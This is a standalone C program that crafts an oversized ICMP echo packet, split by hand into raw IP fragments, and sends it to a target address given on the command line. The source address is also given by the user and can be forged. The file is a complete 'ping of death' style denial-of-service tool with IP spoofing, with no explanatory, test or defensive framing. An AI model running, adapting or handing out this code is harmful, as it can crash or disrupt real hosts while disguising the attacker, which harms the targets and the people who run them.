#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <arpa/inet.h>
#include <sys/socket.h>
#include <netinet/ip.h>
#include <netinet/ip_icmp.h>

#define PACKET_SIZE 65500     // Oversized payload
#define FRAG_SIZE   1480      // Fragment payload size
#define IPHDR_LEN   sizeof(struct iphdr)
#define ICMHDR_LEN  sizeof(struct icmphdr)

// Checksum function
unsigned short checksum(unsigned short *buf, int len) {
    unsigned long sum = 0;
    while (len > 1) {
        sum += *buf++;
        len -= 2;
    }
    if (len) sum += *(unsigned char *)buf;
    sum = (sum >> 16) + (sum & 0xffff);
    sum += (sum >> 16);
    return (unsigned short)(~sum);
}

// Main function
int main(int argc, char *argv[]) {
    if (argc != 3) {
        printf("Usage: %s <source_ip> <target_ip>\n", argv[0]);
        return 1;
    }

    const char *src_ip = argv[1];
    const char *dst_ip = argv[2];

    // Raw socket with IP_HDRINCL
    int sock = socket(AF_INET, SOCK_RAW, IPPROTO_RAW);
    if (sock < 0) {
        perror("socket() failed");
        return 1;
    }

    int on = 1;
    if (setsockopt(sock, IPPROTO_IP, IP_HDRINCL, &on, sizeof(on)) < 0) {
        perror("setsockopt() failed");
        return 1;
    }

    // Destination address
    struct sockaddr_in dest;
    dest.sin_family = AF_INET;
    dest.sin_addr.s_addr = inet_addr(dst_ip);

    // Allocate full ICMP packet (header + payload)
    char *icmp_full = malloc(ICMHDR_LEN + PACKET_SIZE);
    memset(icmp_full, 0xab, ICMHDR_LEN + PACKET_SIZE);  // Fill with pattern
    struct icmphdr *icmp = (struct icmphdr *)icmp_full;
    icmp->type = ICMP_ECHO;
    icmp->code = 0;
    icmp->un.echo.id = htons(0x1234);
    icmp->un.echo.sequence = htons(0x0001);
    icmp->checksum = 0;
    icmp->checksum = checksum((unsigned short *)icmp, ICMHDR_LEN + PACKET_SIZE);

    // Fragmentation loop
    int bytes_left = ICMHDR_LEN + PACKET_SIZE;
    int offset = 0;
    int ip_id = htons(rand() % 65535);

    while (bytes_left > 0) {
        int frag_data_len = (bytes_left > FRAG_SIZE) ? FRAG_SIZE : bytes_left;
        int packet_len = IPHDR_LEN + frag_data_len;
        char *packet = malloc(packet_len);
        memset(packet, 0, packet_len);

        // IP header
        struct iphdr *ip = (struct iphdr *)packet;
        ip->version = 4;
        ip->ihl = 5;
        ip->tos = 0;
        ip->tot_len = htons(packet_len);
        ip->id = ip_id;
        ip->frag_off = htons((offset >> 3) | ((bytes_left > FRAG_SIZE) ? 0x2000 : 0x0000)); // MF flag
        ip->ttl = 64;
        ip->protocol = IPPROTO_ICMP;
        ip->saddr = inet_addr(src_ip);
        ip->daddr = inet_addr(dst_ip);
        ip->check = 0;
        ip->check = checksum((unsigned short *)ip, IPHDR_LEN);

        // Copy fragment data from full ICMP packet
        memcpy(packet + IPHDR_LEN, icmp_full + offset, frag_data_len);

        // Send fragment
        if (sendto(sock, packet, packet_len, 0, (struct sockaddr *)&dest, sizeof(dest)) < 0) {
            perror("sendto() failed");
            free(packet);
            break;
        }

        printf("Sent fragment offset %d (%d bytes)\n", offset, frag_data_len);

        free(packet);
        offset += frag_data_len;
        bytes_left -= frag_data_len;
        usleep(10000); // optional delay
    }

    free(icmp_full);
    close(sock);
    return 0;
}